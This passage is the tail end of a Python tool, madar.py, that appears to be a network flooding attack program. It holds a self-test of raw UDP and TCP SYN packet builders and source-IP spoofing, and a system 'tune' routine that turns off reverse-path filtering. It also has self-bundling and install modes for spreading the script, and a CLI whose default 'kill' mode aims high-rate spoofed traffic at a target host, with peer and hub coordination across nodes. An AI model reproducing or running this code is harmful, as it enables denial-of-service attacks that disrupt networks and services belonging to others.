    s4 = sum4(s)
    f = Frame(d, 8930, b"x" * 32)
    ck("udp", Frame.verify(f.emit(s, s4, 4000, 1)))
    f.patch(8, b"\x37")
    ck("ttl", Frame.verify(f.emit(s, s4, 4000, 2)))
    t = TcpF(d, 404, 0x02, 7, b"", 64)
    ck("syn", TcpF.verify(t.emit(s, s4, 2000, 3)))
    for k, (p, fn) in VEC.items():
        q = fn(0x4242, Rng(9))
        ck("vec " + k, isinstance(q, bytes) and len(q) + 28 <= MAX_FRAME)
    ck("grid", len(GRID) == GRID_MAX and len(set(GRID)) == GRID_MAX)
    ck("trio", set(TRIO) <= set(GRID[:3]))
    ck("clamp", clamp("x", 0, 1, 0.5) == 0.5)
    ck("seal", len(SEAL) == 16 and _seal() == SEAL)
    sp = Spoofer("fixed", "9.9.9.9")
    ck("spoof", sp.next() == ip_b("9.9.9.9"))
    rng = Rng(1)
    tr = BlindTree(4096, 4, GRID)
    ck("root", tr.root("1.2.3.4", rng) >= 3)
    ck("grow", tr.grow(32, rng) > 0)
    tr.rebuild()
    ck("pick", tr.pick(rng) is not None)
    ck("trio node", tr.state()["trio"] >= 3)
    jr = JitRing(707, 18.0, 280, GRID)
    ck("loops", len(jr.slots) == 707)
    ck("periods", all(x[1] > 0 for x in jr.slots))
    ck("phase spread", len({round(x[0] % 1.0, 6) for x in jr.slots}) > 100)
    g = Gov(1000.0, 64)
    ck("gov", g.take(8) == 8)
    m = Meter(0.05)
    m.add(10, 900, 1)
    m.note("udp")
    ck("meter", m.peek()["pps"] > 0 and m.peek()["by"].get("udp") == 1)
    db = DB(":memory:", 0.1)
    db.put("1.2.3.4", 404, "raw1", 2.0)
    time.sleep(0.4)
    ck("db rows", db.state()["nodes"] == 1)
    db.merge([("5.6.7.8", 8930, "raw8", 1.0, 1)])
    ck("db merge", db.state()["merged"] == 1)
    ck("db top", db.top(1)[0][1] == 404)
    db.close()
    r = Router()
    ck("router", isinstance(r.state(), dict))
    ck("lines", all(k in LINES for k in ("st", "tree", "sync", "kill")))
    ck("split", split_target("https://a.tld/x") == "a.tld")
    if bad:
        print("SELFTEST FAIL %d: %s" % (len(bad), ", ".join(bad[:12])))
        return 1
    print("SELFTEST PASS seal %s vec %d grid %d loops %d trio %s"
          % (SEAL, len(VEC), len(GRID), JIT_LOOPS, TRIO))
    return 0


def run_tune(a):
    if not _LINUX:
        print("  لينكس فقط")
        return 0
    keys = {"net.core.rmem_max": "268435456", "net.core.wmem_max": "268435456",
            "net.core.netdev_max_backlog": "250000",
            "net.core.somaxconn": "65535",
            "net.ipv4.ipfrag_high_thresh": "4194304",
            "net.ipv4.ipfrag_time": "2",
            "net.ipv4.ip_local_port_range": "1024 65535",
            "net.ipv4.conf.all.rp_filter": "0",
            "net.ipv4.conf.default.rp_filter": "0",
            "net.ipv4.tcp_syn_retries": "3",
            "fs.file-max": "2097152"}
    done = 0
    for k, v in keys.items():
        try:
            Path("/proc/sys/" + k.replace(".", "/")).write_text(v + "\n")
            done += 1
        except OSError:
            pass
    try:
        Path("/etc/sysctl.d/99-madar.conf").write_text(
            "# madar\n" + "".join("%s = %s\n" % kv for kv in keys.items()))
    except OSError:
        pass
    r = Router()
    if r.iface:
        for feat in ("gro", "gso", "tso", "lro"):
            _sh(["ethtool", "-K", r.iface, feat, "off"])
        _sh(["ip", "link", "set", r.iface, "txqueuelen", "10000"])
    print("  sysctl %d/%d، واجهة %s مضبوطة" % (done, len(keys), r.iface or "-"))
    return 0


def run_send(a):
    try:
        raw = Path(__file__).resolve().read_bytes()
    except (NameError, OSError):
        raw = Path(sys.argv[0]).read_bytes()
    h = hashlib.sha256(raw).hexdigest()
    b64 = base64.b64encode(gzip.compress(raw, 9)).decode()
    print("  seal %s sha256 %s raw %d b64 %d" % (SEAL, h, len(raw), len(b64)))
    out = Path.cwd() / ("madar_%s.py.gz.b64" % SEAL)
    out.write_text("".join(b64[i:i + 76] + "\n" for i in range(0, len(b64), 76)))
    print("  bundle -> %s" % out)
    print("  فك: base64 -d %s | gunzip > madar.py" % out.name)
    return 0


def run_install(a):
    src = Path(__file__).resolve()
    dst = Path(a.install_dest)
    try:
        dst.parent.mkdir(parents=True, exist_ok=True)
        shutil.copy2(src, dst)
        dst.chmod(0o755)
        print("  installed -> %s" % dst)
    except OSError as e:
        print("  failed: %s" % e)
        return 1
    print("  التشغيل: sudo madar kill <host> --sat")
    return 0


# ---------------------------------------------------------------- CLI --

def build_parser():
    p = argparse.ArgumentParser(prog="madar.py")
    p.add_argument("mode", nargs="?", default="kill",
                   choices=("kill", "blind", "jitter", "loc", "link", "sync",
                            "db", "peers", "doctor", "selftest", "info",
                            "tune", "send", "install"))
    p.add_argument("target", nargs="?", default="")
    p.add_argument("--ip", default="")
    p.add_argument("--rate", type=float, default=250_000.0)
    p.add_argument("--pps-cap", type=float, default=0.0)
    p.add_argument("--workers", type=int, default=24)
    p.add_argument("--batch", type=int, default=128)
    p.add_argument("--burst", type=int, default=65536)
    p.add_argument("--duration", type=float, default=0.0)
    p.add_argument("--grid", type=int, default=GRID_MAX)
    p.add_argument("--depth-max", type=int, default=6)
    p.add_argument("--grow", type=int, default=24)
    p.add_argument("--grow-interval", type=float, default=1.0)
    p.add_argument("--jit-loops", type=int, default=JIT_LOOPS)
    p.add_argument("--jit-hz", type=float, default=0.0)
    p.add_argument("--jit-threads", type=int, default=32)
    p.add_argument("--ttl", type=int, default=64)
    p.add_argument("--ttl-jitter", action="store_true", default=True)
    p.add_argument("--no-ttl-jitter", action="store_false", dest="ttl_jitter")
    p.add_argument("--zero", action="store_true")
    p.add_argument("--sat", action="store_true")
    p.add_argument("--direct", action="store_true")
    p.add_argument("--iface", default="")
    p.add_argument("--spoof", choices=Spoofer.MODES, default="random")
    p.add_argument("--spoof-ip", default="")
    p.add_argument("--spoof-net", default="")
    p.add_argument("--max-pool", type=int, default=MAX_POOL)
    p.add_argument("--sock-buf", type=int, default=32 << 20)
    p.add_argument("--db", default="madar.db")
    p.add_argument("--db-interval", type=float, default=0.4)
    p.add_argument("--join", action="store_true")
    p.add_argument("--hub", action="store_true", default=True)
    p.add_argument("--no-hub", action="store_false", dest="hub")
    p.add_argument("--hub-port", type=int, default=HUB_PORT)
    p.add_argument("--hub-interval", type=float, default=3.0)
    p.add_argument("--share", type=int, default=24)
    p.add_argument("--tag", default="")
    p.add_argument("--link", action="store_true")
    p.add_argument("--link-interval", type=float, default=2.0)
    p.add_argument("--loc-interval", type=float, default=6.0)
    p.add_argument("--loc-cycles", type=int, default=8)
    p.add_argument("--top", type=int, default=40)
    p.add_argument("--report", default="")
    p.add_argument("--seed", type=int, default=0)
    p.add_argument("--install-dest", default="/usr/local/bin/madar")
    return p


def main(argv=None):
    argv = list(sys.argv[1:] if argv is None else argv)
    if "--version" in argv:
        print("%s %s %s seal %s" % (BUILD, VER, CODENAME, SEAL))
        return 0
    a = build_parser().parse_args(argv)
    if a.seed:
        random.seed(a.seed)
    a.workers = int(clamp(a.workers, 1, MAX_WORKERS, 24))
    a.batch = int(clamp(a.batch, 1, MAX_BATCH, 128))
    a.grid = int(clamp(a.grid, 8, GRID_MAX, GRID_MAX))
    a.grid_ports = GRID[:a.grid]
    a.jit_loops = int(clamp(a.jit_loops, 1, 4096, JIT_LOOPS))
    a.rate = clamp(a.rate, 1.0, MAX_RATE, 250_000.0)
    a.ttl = int(clamp(a.ttl, 1, 255, 64))
    a.loc_interval = clamp(a.loc_interval, 1.0, 120.0, 6.0)
    if a.sat:
        a.zero = True
        a.hub = True
        a.jit_hz = a.jit_hz or 22.0
        a.depth_max = max(a.depth_max, 8)
    if a.mode == "selftest":
        return run_selftest()
    if a.mode == "info":
        return run_info(a)
    if a.mode == "doctor":
        return run_doctor(a)
    if a.mode == "tune":
        return run_tune(a)
    if a.mode == "send":
        return run_send(a)
    if a.mode == "install":
        return run_install(a)
    if a.mode == "loc":
        return run_loc(a)
    if a.mode == "link":
        return run_link(a)
    if a.mode == "sync":
        return run_sync(a)
    if a.mode == "db":
        return run_db(a)
    if a.mode == "peers":
        return run_peers(a)
    if a.mode == "jitter":
        return run_jitter(a)
    return run_kill(a)


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        sys.exit(130)
